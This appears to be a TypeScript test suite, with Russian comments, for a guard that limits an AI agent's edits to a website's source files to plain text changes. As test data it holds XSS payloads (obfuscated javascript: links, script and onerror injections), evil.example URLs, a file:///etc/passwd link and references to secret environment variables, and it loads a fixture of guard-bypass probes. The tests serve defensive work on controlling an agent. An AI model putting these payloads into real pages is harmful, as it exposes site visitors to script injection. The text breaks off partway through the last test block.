/**
 * T-117 PR-4c, круги 5–10: режим «только литералы». Агент не меняет код. Круг 10: правка
 * только в файле статичной разметки, плюс белый список позиций круга 9. Сток с нелитералом
 * по-прежнему закрывает файл. Слой круга 4 обязателен и для базы. Новые файлы кода — отказ.
 */
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  decodeHtmlEntities,
  judgeAgentEdit,
  judgeEditableBase,
  judgeLiteralOnlyEdit,
  judgeNewFile,
  judgeNewFilePath,
} from '@/lib/agents/execution/code-change-literal-edit';
import { judgeAgentContent, __setTypescriptForTests } from '@/lib/agents/execution/code-change-content';

const PAGE = 'app/(site)/x/page.tsx';
const ROOT = join(__dirname, '..', '..');

const ok = (base: string, next: string, path = PAGE) => judgeAgentEdit({ path, base, next });
const refused = (base: string, next: string, path = PAGE) => !judgeAgentEdit({ path, base, next }).ok;
const reason = (base: string, next: string, path = PAGE): string => {
  const v = judgeAgentEdit({ path, base, next });
  return v.ok ? '' : v.reason;
};

/** Базовый файл с текстом в разных позициях. */
const BASE = `import Link from 'next/link';
import { Hero } from '@/components/homepage/Hero';

export const metadata = { title: 'Туры на Камчатку', description: 'Лучшие маршруты', alternates: { canonical: '/tours' } };

const ITEMS = [{ label: 'Вулканы', href: '/volcanoes' }, { label: 'Океан', href: '/ocean' }];

export default function Page({ open }: { open: boolean }) {
  const title = 'Добро пожаловать';
  return (
    <main className="page">
      <h1 title="Заголовок">{title}</h1>
      <p>Выберите тур мечты.</p>
      <Link href="/tours" className="btn">Все туры</Link>
      <a href="https://example.com/a" rel="noopener noreferrer">Партнёр</a>
      <img src="/images/a.webp" alt="Вулкан" />
      <Hero heading="Камчатка" ctaHref="/catalog" />
      <span>{open ? 'Открыто' : 'Закрыто'}</span>
      <input type="text" placeholder="Поиск" name="q" />
      <ul>{ITEMS.map((i) => <li key={i.href}><Link href={i.href}>{i.label}</Link></li>)}</ul>
    </main>
  );
}
`;

const WITH_CLIENT = `'use client';
` + BASE;

const WITH_JSONLD = `import { jsonLdHtml } from '@/lib/seo/json-ld-html';
` + BASE.replace(
  '</main>',
  '      <script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLdHtml({ a: \'один\' }) }} />\n    </main>',
);

const sub = (from: string, to: string) => {
  if (!BASE.includes(from)) throw new Error('нет подстроки в BASE: ' + from);
  return BASE.replace(from, to);
};

describe('PR-4c, круг 5: правка текста проходит', () => {
  it.each([
    ['JSX-текст в p', 'Выберите тур мечты.', 'Выберите свой тур.'],
    ['атрибут title у h1', 'title="Заголовок"', 'title="Новый заголовок"'],
    ['атрибут alt у img', 'alt="Вулкан"', 'alt="Вулкан Ключевская"'],
    ['placeholder', 'placeholder="Поиск"', 'placeholder="Найти тур"'],
    ['перекавычивание той же строки', "'Добро пожаловать'", '"Добро пожаловать"'],
  ])('%s', (_n, from, to) => {
    expect(ok(BASE, sub(from, to)), reason(BASE, sub(from, to))).toEqual({ ok: true });
  });

  it('пробелы и переводы строк между токенами не структура', () => {
    expect(ok(BASE, BASE.replace('<main className="page">', '<main   className="page"  >').replace(/\n/g, '\r\n'))).toEqual({ ok: true });
  });

  it('без изменений — проходит', () => {
    expect(ok(BASE, BASE)).toEqual({ ok: true });
  });

  it("{'текст'} в p и текст в h2/li проходят", () => {
    const expr = "export default function P(){ return <p>{'Здравствуйте'}</p>; }";
    expect(ok(expr, expr.replace('Здравствуйте', 'Добрый день'))).toEqual({ ok: true });
    const h2 = 'export default function P(){ return <h2>Маршруты</h2>; }';
    expect(ok(h2, h2.replace('Маршруты', 'Маршруты Камчатки'))).toEqual({ ok: true });
    const li = 'export default function P(){ return <ul><li>Вулкан</li></ul>; }';
    expect(ok(li, li.replace('Вулкан', 'Вулкан Толбачик'))).toEqual({ ok: true });
  });
});

describe('PR-4c, круги 8–9: вне белого списка позиций — отказ', () => {
  it.each([
    ['текст в импортном компоненте Link', '>Все туры<', '>Каталог туров<'],
    ['метаданные: title', "title: 'Туры на Камчатку'", "title: 'Туры по Камчатке'"],
    ['метаданные: description', "description: 'Лучшие маршруты'", "description: 'Лучшие маршруты и цены'"],
    ['метаданные: canonical', "canonical: '/tours'", "canonical: '/catalog'"],
    ['className', 'className="page"', 'className="page wide"'],
    ['href на /путь', 'href="/tours"', 'href="/catalog/tours"'],
    ['href на #якорь', 'href="/tours"', 'href="#tours"'],
    ['https в href', 'href="https://example.com/a"', 'href="https://example.org/b"'],
    ['mailto', 'href="https://example.com/a"', 'href="mailto:info@example.com"'],
    ['tel', 'href="https://example.com/a"', 'href="tel:+79000000000"'],
    ['проп компонента', 'heading="Камчатка"', 'heading="Земля вулканов"'],
    ['проп-ссылка', 'ctaHref="/catalog"', 'ctaHref="/routes"'],
    ['строка в переменной', "'Добро пожаловать'", "'Привет, путешественник'"],
    ['ветка условия', "'Открыто'", "'Работаем'"],
    ['поле в массиве', "label: 'Вулканы'", "label: 'Вулканы и гейзеры'"],
    ['ссылка в массиве', "href: '/volcanoes'", "href: '/places/volcanoes'"],
  ])('%s — отказ', (_n, from, to) => {
    expect(refused(BASE, sub(from, to)), reason(BASE, sub(from, to))).toBe(true);
  });
});

describe('PR-4c, круг 5: структурная правка — отказ', () => {
  it.each([
    ['новый атрибут', 'className="page"', 'className="page" id="x"'],
    ['новый атрибут onClick', '<p>', '<p onClick={() => {}}>'],
    ['удалён атрибут', ' className="btn"', ''],
    ['новый тег', '<p>Выберите тур мечты.</p>', '<p>Выберите тур мечты.</p><p>ещё</p>'],
    ['удалён тег', '<p>Выберите тур мечты.</p>', ''],
    ['переименован тег', '<p>Выберите тур мечты.</p>', '<div>Выберите тур мечты.</div>'],
    ['тег стал script', '<p>Выберите тур мечты.</p>', '<script>Выберите тур мечты.</script>'],
    ['новый импорт', "import Link from 'next/link';", "import Link from 'next/link';\nimport { pool } from '@/lib/db-pool';"],
    ['импорт type', "import Link from 'next/link';", "import Link from 'next/link';\nimport type { location } from '@/components/x';"],
    ['переименован идентификатор', 'const title =', 'const heading ='],
    ['изменён идентификатор в использовании', '{title}', '{ITEMS}'],
    ['изменено число', '<li key={i.href}>', '<li key={i.href + 1}>'],
    ['изменён оператор', 'open ? ', 'open || '],
    ['добавлена точка с запятой', "const title = 'Добро пожаловать';", "const title = 'Добро пожаловать';;"],
    ['удалена точка с запятой', "const title = 'Добро пожаловать';", "const title = 'Добро пожаловать'"],
    ['новая функция', 'export default function Page', 'function z() {}\nexport default function Page'],
    ['declare', 'export const metadata', "declare const location: any;\nexport const metadata"],
    ['namespace', 'export const metadata', 'namespace N { export const a = 1; }\nexport const metadata'],
    ['новый spread', '<Hero heading="Камчатка"', '<Hero {...open} heading="Камчатка"'],
    ['динамический тег', '<p>Выберите тур мечты.</p>', "{(() => { const Tag: any = 'scr' + 'ipt'; return <Tag src=\"/x.js\" />; })()}"],
    ['createElement', '<p>Выберите тур мечты.</p>', "{createElement('script', { src: '/x.js' })}"],
    ['изменён ключ объекта', "label: 'Вулканы'", "lab: 'Вулканы'"],
    ['порядок элементов', "<h1 title=\"Заголовок\">{title}</h1>\n      <p>Выберите тур мечты.</p>", "<p>Выберите тур мечты.</p>\n      <h1 title=\"Заголовок\">{title}</h1>"],
    ['ts-ignore добавлен', 'export default function Page', '// @ts-ignore\nexport default function Page'],
    ['директива jsxImportSource', 'import Link from', "/** @jsxImportSource evil */\nimport Link from"],
    ['комментарий изменён', 'export default function Page', '// привет\nexport default function Page'],
    ['обычный комментарий удалён/добавлен внутри', '<p>Выберите', '{/* x */}<p>Выберите'],
    ['тип изменён', '{ open: boolean }', '{ open: any }'],
    ['as any', "'Добро пожаловать';", "'Добро пожаловать' as any;"],
    ['закрытие скобкой и новая конструкция', 'return (', 'if (open) { fetch("/x"); }\n  return ('],
  ])('%s', (_n, from, to) => {
    expect(refused(BASE, sub(from, to)), reason(BASE, sub(from, to))).toBe(true);
  });

  it('новое содержимое не разбирается — отказ', () => {
    expect(refused(BASE, BASE + '\n<div>')).toBe(true);
    expect(refused(BASE, 'export default function P(){ return <div> }')).toBe(true);
  });

  it('исходник не получен, пустой или не разбирается — отказ', () => {
    expect(judgeAgentEdit({ path: PAGE, base: '', next: BASE }).ok).toBe(false);
    expect(judgeLiteralOnlyEdit(PAGE, undefined, BASE).ok).toBe(false);
    expect(judgeLiteralOnlyEdit(PAGE, null, BASE).ok).toBe(false);
    expect(judgeAgentEdit({ path: PAGE, base: 'export default function P(){ return <div> }', next: BASE }).ok).toBe(false);
  });

  it('вход не строка, не TS-файл или слишком большой — отказ без исключения', () => {
    expect(judgeLiteralOnlyEdit(PAGE, BASE, 5 as unknown as string).ok).toBe(false);
    expect(judgeLiteralOnlyEdit('a/b.js', BASE, BASE).ok).toBe(false);
    expect(judgeAgentEdit({ path: 'components/x/a.js', base: 'x', next: 'y' }).ok).toBe(false);
    const big = 'export const a = "' + 'x'.repeat(130_000) + '";';
    expect(judgeAgentEdit({ path: PAGE, base: big, next: big }).ok).toBe(false);
  });

  it('глубокая вложенность и сломанный парсер — отказ, не падение', () => {
    const deep = (n: number) => `export const x = ${'('.repeat(n)}1${')'.repeat(n)};`;
    expect(() => judgeAgentEdit({ path: PAGE, base: deep(10), next: deep(5000) })).not.toThrow();
    expect(refused(deep(10), deep(5000))).toBe(true);
    expect(refused(deep(2000), deep(2000).replace('1', '2'))).toBe(true);
    __setTypescriptForTests(null);
    try {
      expect(judgeAgentEdit({ path: PAGE, base: BASE, next: BASE }).ok).toBe(false);
    } finally {
      __setTypescriptForTests(undefined);
    }
  });
});

describe('PR-4c, круг 5: опасные значения литералов', () => {
  it.each([
    ['javascript:', 'href="/tours"', 'href="javascript:alert(1)"'],
    ['регистр', 'href="/tours"', 'href="JaVaScRiPt:alert(1)"'],
    ['пробел впереди', 'href="/tours"', 'href=" javascript:alert(1)"'],
    ['таб внутри', 'href="/tours"', 'href="java\tscript:alert(1)"'],
    ['перевод строки внутри', 'href="/tours"', 'href="java\nscript:alert(1)"'],
    ['сущность &#106;', 'href="/tours"', 'href="&#106;avascript:alert(1)"'],
    ['сущность &#x6A;', 'href="/tours"', 'href="&#x6A;avascript:alert(1)"'],
    ['сущность без ;', 'href="/tours"', 'href="&#106avascript:alert(1)"'],
    ['&colon;', 'href="/tours"', 'href="javascript&colon;alert(1)"'],
    ['escape \\u006a в строке', "label: 'Вулканы'", "label: '\\u006aavascript:alert(1)'"],
    ['полноширинные', 'href="/tours"', 'href="ｊａｖａｓｃｒｉｐｔ：alert(1)"'],
    ['vbscript', 'href="/tours"', 'href="vbscript:msgbox(1)"'],
    ['data:text/html', 'href="/tours"', 'href="data:text/html,<b>x</b>"'],
    ['data: в src', 'src="/images/a.webp"', 'src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4="'],
    ['blob:', 'href="/tours"', 'href="blob:https://x/1"'],
    ['file:', 'href="/tours"', 'href="file:///etc/passwd"'],
    ['протокол-относительный //', 'href="/tours"', 'href="//evil.example/x"'],
    ['/\\', 'href="/tours"', 'href="/\\evil.example"'],
    ['относительный без слэша в href', 'href="/tours"', 'href="tours"'],
    ['./ в href', 'href="/tours"', 'href="./tours"'],
    ['ftp в href', 'href="/tours"', 'href="ftp://x/y"'],
    ['/api в href', 'href="/tours"', 'href="/api/admin/x"'],
    ['/_next в src', 'src="/images/a.webp"', 'src="/_next/image?url=x"'],
    ['пропп ctaHref javascript', 'ctaHref="/catalog"', 'ctaHref="javascript:alert(1)"'],
    ['пропп ctaHref без слэша', 'ctaHref="/catalog"', 'ctaHref="evil.example"'],
    ['поле href в массиве', "href: '/volcanoes'", "href: 'javascript:alert(1)'"],
    ['canonical javascript', "canonical: '/tours'", "canonical: 'javascript:1'"],
    ['<script в тексте', 'Выберите тур мечты.', 'Выберите <script>alert(1)</script>'],
    ['<script в строке', "'Добро пожаловать'", "'<script>alert(1)</script>'"],
    ['<img onerror в строке', "'Добро пожаловать'", "'<img src=x onerror=alert(1)>'"],
    ['<iframe в строке', "'Добро пожаловать'", "'<iframe src=//evil></iframe>'"],
    ['on…= в строке', "'Добро пожаловать'", "'x\" onmouseover=alert(1) y=\"'"],
    ['&lt;script&gt; в тексте', 'Выберите тур мечты.', 'Выберите &lt;script&gt;alert(1)&lt;/script&gt;'],
    ['\\u003cscript в строке', "'Добро пожаловать'", "'\\u003cscript>alert(1)'"],
    ['NUL в строке', "'Добро пожаловать'", "'a\\u0000b'"],
    ['bidi в строке', "'Добро пожаловать'", "'a\\u202eb'"],
    ['строка → script (имя тега)', "label: 'Вулканы'", "label: 'script'"],
    ['строка → SCRIPT', "label: 'Вулканы'", "label: ' SCRIPT '"],
    ['строка → iframe', "'Добро пожаловать'", "'iframe'"],
    ['строка → object', "'Добро пожаловать'", "'object'"],
  ])('%s', (_n, from, to) => {
    expect(refused(BASE, sub(from, to)), reason(BASE, sub(from, to))).toBe(true);
  });

  it('заморожены атрибуты-поведение', () => {
    for (const [from, to] of [
      ['type="text"', 'type="hidden"'],
      ['rel="noopener noreferrer"', 'rel="opener"'],
      ['name="q"', 'name="password"'],
    ] as const) expect(refused(BASE, sub(from, to)), from).toBe(true);
    const withTarget = 'export default function P(){ return <a href="/tours" target="_blank">Туры</a>; }';
    expect(refused(withTarget, withTarget.replace('target="_blank"', 'target="_top"'))).toBe(true);
  });

  it('заморожены позиции: import, директива, ключ, сравнение, аргумент вызова, <script>', () => {
    expect(refused(BASE, sub("'next/link'", "'next/script'"))).toBe(true);
    expect(refused(BASE, sub("'@/components/homepage/Hero'", "'@/lib/db-pool'"))).toBe(true);
    expect(refused(WITH_CLIENT, WITH_CLIENT.replace("'use client'", "'use server'"))).toBe(true);
    expect(refused(WITH_CLIENT, WITH_CLIENT.replace("'use client'", "'use strict'"))).toBe(true);
    expect(refused(WITH_JSONLD, WITH_JSONLD.replace('type="application/ld+json"', 'type="text/javascript"'))).toBe(true);
    expect(refused(WITH_JSONLD, WITH_JSONLD.replace("{ a: 'один' }", "{ a: 'два' }"))).toBe(true);
    expect(refused(WITH_JSONLD, WITH_JSONLD.replace("{ a: 'один' }", "{ a: '<b>x</b>' }"))).toBe(true);
    const withCalls = BASE.replace('const title =', "const q = fetch('/api/a'); const u = new URL('/a', 'https://a.b'); const c = title2 === 'x';\n  const title =");
    const edit = (a: string, b: string) => withCalls.replace(a, b);
    expect(refused(withCalls, edit("fetch('/api/a')", "fetch('/api/b')"))).toBe(true);
    expect(refused(withCalls, edit("new URL('/a'", "new URL('/b'"))).toBe(true);
    expect(refused(withCalls, edit("=== 'x'", "=== 'y'"))).toBe(true);
    expect(refused(withCalls, edit("'https://a.b'", "'https://c.d'"))).toBe(true);
  });

  it('шаблоны: без подстановок можно, с подстановкой — нет', () => {
    const b = 'export const a = `Привет`; export const b = `Привет, ${a}!`; export default function P() { return null; }';
    expect(refused(b, b.replace('`Привет`', '`Здравствуйте`'))).toBe(true);
    expect(refused(b, b.replace('`Привет, ${', '`Здравствуйте, ${'))).toBe(true);
    expect(refused(b, b.replace('`Привет`', '`<script>`'))).toBe(true);
  });

  it('теги скрипта и стиля в JSX: их литералы не меняются; база с <script> не правится (слой круга 4)', () => {
    const b = 'export default function P() { return <div><style>{"a{color:red}"}</style><script>{"1"}</script><p>x</p></div>; }';
    expect(refused(b, b.replace('a{color:red}', 'a{color:blue}'))).toBe(true);
    expect(refused(b, b.replace('"1"', '"2"'))).toBe(true);
    // файл с несанкционированным <script> слой круга 4 не проходит — править нельзя даже соседний текст
    expect(refused(b, b.replace('<p>x</p>', '<p>y</p>'))).toBe(true);
    expect(reason(b, b.replace('<p>x</p>', '<p>y</p>'))).toContain('<script>');
    const styleOnly = 'export default function P() { return <div><style>{"a{color:red}"}</style><p>x</p></div>; }';
    expect(refused(styleOnly, styleOnly.replace('a{color:red}', 'a{color:blue}'))).toBe(true);
    expect(ok(styleOnly, styleOnly.replace('<p>x</p>', '<p>y</p>'))).toEqual({ ok: true });
    const c = 'export default function P() { return <script type="application/ld+json" src="/a.js" async />; }';
    expect(refused(c, c.replace('"/a.js"', '"https://evil.example/x.js"'))).toBe(true);
    expect(refused(c, c.replace('"application/ld+json"', '"text/javascript"'))).toBe(true);
    const d = "const T = { S: 'div' };\nexport default function P() { return <T.S>x</T.S>; }";
    expect(refused(d, d.replace("'div'", "'script'"))).toBe(true);
  });

  it('конфиг сегмента Next не меняется', () => {
    const b = "export const dynamic = 'force-dynamic';\nexport const runtime = 'nodejs';\nexport default function P() { return null; }";
    expect(refused(b, b.replace('force-dynamic', 'force-static'))).toBe(true);
    expect(refused(b, b.replace("'nodejs'", "'edge'"))).toBe(true);
  });

  it('decodeHtmlEntities: прямые проверки', () => {
    expect(decodeHtmlEntities('&#106;&#x61;&amp;&colon;&unknown;')).toBe('ja&:&unknown;');
  });
});

describe('PR-4c, круг 5: новые файлы', () => {
  it.each([
    'app/new-thing/page.tsx', 'components/shared/New.tsx', 'lib/landings/texts-batch9.ts', 'components/x/a.js',
    'components/x/a.jsx', 'components/x/a.mjs', 'components/x/a.cjs', 'components/x/a.mts', 'components/x/a.cts',
    'content/places-update/a.mdx', 'content/a.json', 'content/a.svg', 'content/a.html', 'content/a',
  ])('код и неизвестное — отказ: %s', (p) => {
    expect(judgeNewFilePath(p).ok).toBe(false);
    expect(judgeNewFile(p, 'export default function P() { return null; }').ok).toBe(false);
    expect(judgeAgentEdit({ path: p, base: null, next: 'export const a = 1;' }).ok).toBe(false);
  });

  it('.md, .txt, .css проходят прежним судьёй', () => {
    expect(judgeNewFile('content/places-update/a.md', '# Вулкан\n\nТекст про вулкан.').ok).toBe(true);
    expect(judgeNewFile('content/a.txt', 'Текст').ok).toBe(true);
    expect(judgeNewFile('app/about/page.module.css', '.a { color: red }').ok).toBe(true);
    expect(judgeNewFile('content/a.md', '<script>alert(1)</script>').ok).toBe(false);
    expect(judgeNewFile('content/a.md', '[x](javascript:alert(1))').ok).toBe(false);
    expect(judgeNewFile('content/a.md', '<img src=x onerror=alert(1)>').ok).toBe(false);
    expect(judgeNewFile('app/a/p.module.css', '@import url(https://evil.example/a.css);').ok).toBe(false);
  });

  it('.mdx закрыт: и новый, и существующий — import/export и {выражения} исполняются', () => {
    expect(judgeNewFile('content/a.mdx', '# Привет').ok).toBe(false);
    expect(judgeAgentEdit({ path: 'content/a.mdx', base: '# a', next: '# b' }).ok).toBe(false);
    expect(judgeAgentContent('content/a.mdx', 'import x from "y";\n\n{process.env.X}').ok).toBe(false);
  });

  it('существующий .md/.txt/.css: прежние правила', () => {
    expect(judgeAgentEdit({ path: 'content/a.md', base: '# a', next: '# b' }).ok).toBe(true);
    expect(judgeAgentEdit({ path: 'content/a.md', base: '# a', next: '<script>x</script>' }).ok).toBe(false);
  });
});

describe('PR-4c, круг 5: базовый файл с серверным слоем не правится', () => {
  it.each([
    ["import { pool } from '@/lib/db-pool';\n" + BASE, 'db-pool'],
    ["import { x } from '@/lib/auth/session';\n" + BASE, 'auth'],
    ['const k = process.env.JWT_SECRET;\n' + BASE, 'process.env'],
    ["'use\\x20server';\n" + BASE, 'use server'],
    ["const m = import(name);\n" + BASE, 'import()'],
    ["const r = require('fs');\n" + BASE, 'require'],
    ["const r = eval('1');\n" + BASE, 'eval'],
    ["const f = new Function('return 1');\n" + BASE, 'Function'],
    ["const h = (el: any) => { el.innerHTML = 'x'; };\n" + BASE, 'innerHTML'],
  ])('база «%s»', (b, needle) => {
    const v = judgeAgentEdit({ path: PAGE, base: b, next: b });
    expect(v.ok).toBe(false);
    if (!v.ok) expect(v.reason).toContain(needle);
    expect(judgeEditableBase(PAGE, b).ok).toBe(false);
  });

  it('process.env.NEXT_PUBLIC_* в базе допустим', () => {
    const b = "const u = process.env.NEXT_PUBLIC_SITE_URL ?? 'https://vedarai.ru';\n" + BASE;
    expect(judgeEditableBase(PAGE, b).ok).toBe(true);
  });
});

describe('PR-4c, круг 5: вторая линия (круг 4) на новом содержимом', () => {
  it('если база проходит судью круга 4, новое обязано пройти тоже', () => {
    expect(judgeAgentContent(PAGE, BASE, 'текущий файл').ok).toBe(true);
    const v = judgeAgentEdit({ path: PAGE, base: BASE, next: BASE.replace("import Link from 'next/link';", "import Link from 'next/link';\nimport { pool } from '@/lib/db-pool';") });
    expect(v.ok).toBe(false);
    if (!v.ok) expect(v.reason).toContain('db-pool');
  });
});

// ── Обходы читателя круга 4 (/tmp/probe*) и круга 3: каждый обязан отказаться ──────────

interface Probe { label: string; src: string }
const PROBES: Probe[] = (JSON.parse(readFileSync(join(ROOT, 'tests/unit/fixtures/code-change-reader-probes.json'), 'utf-8')) as Array<[string, string]>)
  .map(([label, src]) => ({ label, src }));

describe('PR-4c, круг 5: все обходы читателей отказываются в режиме литералов', () => {
  it('набор обходов не пуст', () => {
    expect(PROBES.length).toBeGreaterThan(200);
  });

  it('как новый файл кода (.tsx): отказ всех', () => {
    const passed = PROBES.filter((p) => judgeAgentEdit({ path: PAGE, base: null, next: p.src }).ok).map((p) => p.label);
    expect(passed).toEqual([]);
  });

  it('как правка существующего файла (база — обычная страница): отказ всех', () => {
    const passed = PROBES.filter((p) => judgeAgentEdit({ path: PAGE, base: BASE, next: p.src }).ok).map((p) => p.label);
    expect(passed).toEqual([]);
  });

  it('как правка поверх самого себя с изменённым литералом: отказ всех, где литерал можно проверить', () => {
    // база — тот же исходник; в режиме литералов правки нет, но «код обходов» может уже лежать в базе:
    // тогда база с серверными свойствами (eval, innerHTML, process…) не правится, остальное не меняется структурно.
    for (const p of PROBES) {
      const mutated = p.src.replace(/'([^'\n\\]{1,40})'/, "'javascript:alert(1)'");
      if (mutated === p.src) continue;
      const v = judgeAgentEdit({ path: PAGE, base: p.src, next: mutated });
      expect(v.ok, p.label).toBe(false);
    }
  });
});

// ── Реальные файлы из разрешённых путей ────────────────────────────────────────

const REAL = [
  'app/offline/page.tsx',
];

/** Экспортируемый компонент или текст только в Link/фрагменте — круг 10 такие правки не берёт. */
const REAL_NO_WHITELIST_TEXT = [
  'components/layout/Footer.tsx',
  'components/rental/RentalCompanyPage.tsx',
  'components/places/PlaceHero.tsx',
  'app/fish/page.tsx',
];

const REAL_DYNAMIC_TAG = [
  'app/about/page.tsx',
  'components/tools/ToolCard.tsx',
];

function candidates(path: string, text: string): Array<{ start: number; end: number; kind: 'jsx' | 'str'; value: string }> {
  // тот же разбор, что и в сторожe: нужен typescript
  const ts = require('typescript') as typeof import('typescript');
  const sf = ts.createSourceFile(path, text, ts.ScriptTarget.Latest, true, ts.ScriptKind.TSX);
  const out: Array<{ start: number; end: number; kind: 'jsx' | 'str'; value: string }> = [];
  const walk = (n: import('typescript').Node) => {
    if (n.kind === ts.SyntaxKind.JsxText && /[А-Яа-яA-Za-z]{3}/.test((n as import('typescript').JsxText).text)) out.push({ start: n.pos, end: n.end, kind: 'jsx', value: (n as import('typescript').JsxText).text });
    else if (n.kind === ts.SyntaxKind.StringLiteral && /^[А-Яа-я][А-Яа-я ]{5,}/.test((n as import('typescript').StringLiteral).text)) out.push({ start: n.getStart(sf), end: n.end, kind: 'str', value: n.getText(sf) });
    ts.forEachChild(n, walk);
  };
  walk(sf);
  return out;
}

describe('PR-4c, круг 5: реальные .tsx из разрешённых путей', () => {
  it.each(REAL)('%s: правка текста проходит, структурная правка — отказ', (file) => {
    const text = readFileSync(join(ROOT, file), 'utf-8');
    expect(judgeEditableBase(file, text).ok, file).toBe(true);
    const cands = candidates(file, text);
    expect(cands.length, `в ${file} нет текста для правки`).toBeGreaterThan(0);
    let passedOnce = false;
    for (const c of cands.slice(0, 40)) {
      const mod = c.kind === 'jsx' ? c.value.replace(/([А-Яа-яA-Za-z]{3,})/, '$1 (обновлено)') : c.value.slice(0, -1) + ' (обновлено)' + c.value.slice(-1);
      const next = text.slice(0, c.start) + mod + text.slice(c.end);
      if (judgeAgentEdit({ path: file, base: text, next }).ok) { passedOnce = true; break; }
    }
    expect(passedOnce, `${file}: ни одна текстовая правка не прошла`).toBe(true);

    // структурные правки того же файла
    const first = cands[0];
    const withTag = text.slice(0, first.start) + '<b>ещё</b>' + text.slice(first.start);
    expect(judgeAgentEdit({ path: file, base: text, next: withTag }).ok, 'новый тег').toBe(false);
    expect(judgeAgentEdit({ path: file, base: text, next: text + '\nexport const z = 1;\n' }).ok, 'новая конструкция').toBe(false);
    expect(judgeAgentEdit({ path: file, base: text, next: text.replace(/\bexport\b/, 'export const q = fetch("/x");\nexport') }).ok, 'новый вызов').toBe(false);
    expect(judgeAgentEdit({ path: file, base: text, next: text.replace(/^('use client';?\n)/, "$1import { pool } from '@/lib/db-pool';\n") + "\nimport { pool } from '@/lib/db-pool';" }).ok, 'импорт db').toBe(false);
  });

  it('app/gear/page.tsx: только metadata, без JSX-текста — правка title отказана', () => {
    const file = 'app/gear/page.tsx';
    const text = readFileSync(join(ROOT, file), 'utf-8');
    expect(judgeEditableBase(file, text).ok).toBe(true);
    const next = text.replace('Аренда снаряжения на Камчатке', 'Аренда снаряжения');
    expect(next).not.toBe(text);
    expect(judgeAgentEdit({ path: file, base: text, next }).ok).toBe(false);
  });

  it.each(REAL_NO_WHITELIST_TEXT)('%s: видимый текст не в белом списке круга 9 — правка отказана', (file) => {
    const text = readFileSync(join(ROOT, file), 'utf-8');
    expect(judgeEditableBase(file, text).ok, file).toBe(true);
    const cands = candidates(file, text);
    expect(cands.length, `в ${file} нет текста`).toBeGreaterThan(0);
    let passed = 0;
    for (const c of cands.slice(0, 40)) {
      const mod = c.kind === 'jsx' ? c.value.replace(/([А-Яа-яA-Za-z]{3,})/, '$1 (обновлено)') : c.value.slice(0, -1) + ' (обновлено)' + c.value.slice(-1);
      const next = text.slice(0, c.start) + mod + text.slice(c.end);
      if (judgeAgentEdit({ path: file, base: text, next }).ok) passed += 1;
    }
    expect(passed, `${file}: правка текста в Link/фрагменте/компоненте не должна проходить`).toBe(0);
  });

  it.each(REAL_DYNAMIC_TAG)('%s: динамический тег закрывает правку текста всего файла', (file) => {

    const text = readFileSync(join(ROOT, file), 'utf-8');
    expect(judgeEditableBase(file, text).ok, file).toBe(true);
    const cands = candidates(file, text);
    expect(cands.length, `в ${file} нет текста для правки`).toBeGreaterThan(0);
    const c = cands[0];
    const mod = c.kind === 'jsx' ? c.value.replace(/([А-Яа-яA-Za-z]{3,})/, '$1 (обновлено)') : c.value.slice(0, -1) + ' (обновлено)' + c.value.slice(-1);
    const next = text.slice(0, c.start) + mod + text.slice(c.end);
    const v = judgeAgentEdit({ path: file, base: text, next });
    expect(v.ok, `${file}: ожидался отказ из-за динамического тега`).toBe(false);
    if (!v.ok) expect(v.reason).toMatch(/динамический тег/);
  });

  it('ссылка на /путь в реальном файле: href в круге 8 не меняется (ни свой путь, ни https, ни javascript:)', () => {
    const file = 'components/layout/Footer.tsx';
    const text = readFileSync(join(ROOT, file), 'utf-8');
    const m = /href="(\/[a-z0-9\-/]+)"/.exec(text);
    expect(m, 'в Footer нет href="/путь"').not.toBeNull();
    const swap = (to: string) => text.replace(`href="${(m as RegExpExecArray)[1]}"`, `href="${to}"`);
    // круг 8: href не в белом списке — любая смена ссылки отказана, в том числе «свой» путь и https
    expect(judgeAgentEdit({ path: file, base: text, next: swap('/catalog/tours') }).ok).toBe(false);
    expect(judgeAgentEdit({ path: file, base: text, next: swap('javascript:alert(1)') }).ok).toBe(false);
    expect(judgeAgentEdit({ path: file, base: text, next: swap('//evil.example') }).ok).toBe(false);
    expect(judgeAgentEdit({ path: file, base: text, next: swap('data:text/html,x') }).ok).toBe(false);
    expect(judgeAgentEdit({ path: file, base: text, next: swap('https://evil.example/') }).ok).toBe(false);
  });
});

describe('PR-4c, круг 5: сеть, формы, CSS url()', () => {
  const HERO = "function Hero({ endpoint, label }: { endpoint: string; label: string }) { return <span>{label}</span>; }\n";
  const NET = HERO + "export default function P() { const go = () => fetch('/x'); return <div><a href=\"/a\">а</a><form action=\"/f\"><button>б</button></form><Hero endpoint=\"/lead\" label=\"в\" /></div>; }";
  const PLAIN = HERO + "export default function P() { return <div><a href=\"/a\">а</a><form action=\"/f\"><button>б</button></form><Hero endpoint=\"/lead\" label=\"в\" /></div>; }";

  it('action/formAction — только свой сайт, даже без fetch', () => {
    for (const base of [NET, PLAIN]) {
      expect(refused(base, base.replace('action="/f"', 'action="/g"'))).toBe(true);
      expect(refused(base, base.replace('action="/f"', 'action="https://evil.example/c"')), base).toBe(true);
      expect(refused(base, base.replace('action="/f"', 'action="mailto:a@b.c"'))).toBe(true);
    }
  });

  it('файл с fetch: абсолютный адрес вне href/src не допускается, в href — допускается', () => {
    expect(refused(NET, NET.replace('endpoint="/lead"', 'endpoint="https://evil.example/c"'))).toBe(true);
    expect(refused(NET, NET.replace('endpoint="/lead"', 'endpoint="//evil.example/c"'))).toBe(true);
    expect(refused(NET, NET.replace('href="/a"', 'href="https://example.org/a"'))).toBe(true);
    expect(refused(NET, NET.replace('endpoint="/lead"', 'endpoint="/lead2"'))).toBe(true);
    expect(refused(PLAIN, PLAIN.replace('endpoint="/lead"', 'endpoint="https://example.org/c"'))).toBe(true);
  });

  it('url(…) с внешним адресом и @import в значении — отказ', () => {
    const b = "const BG = 'url(/a.webp)';\nexport default function P() { return <div className={BG}>x</div>; }";
    expect(refused(b, b.replace('url(/a.webp)', 'url(/b.webp)'))).toBe(true);
    expect(refused(b, b.replace('url(/a.webp)', 'url(https://evil.example/p.gif)'))).toBe(true);
    expect(refused(b, b.replace('url(/a.webp)', 'url(//evil.example/p.gif)'))).toBe(true);
    expect(refused(b, b.replace('url(/a.webp)', 'url(javascript:1)'))).toBe(true);
    // style — поведение, а не текст: значения внутри style не меняются
    const st = "export default function P() { return <div style={{ color: 'red' }}>x</div>; }";
    expect(refused(st, st.replace("'red'", "'blue'"))).toBe(true);
  });

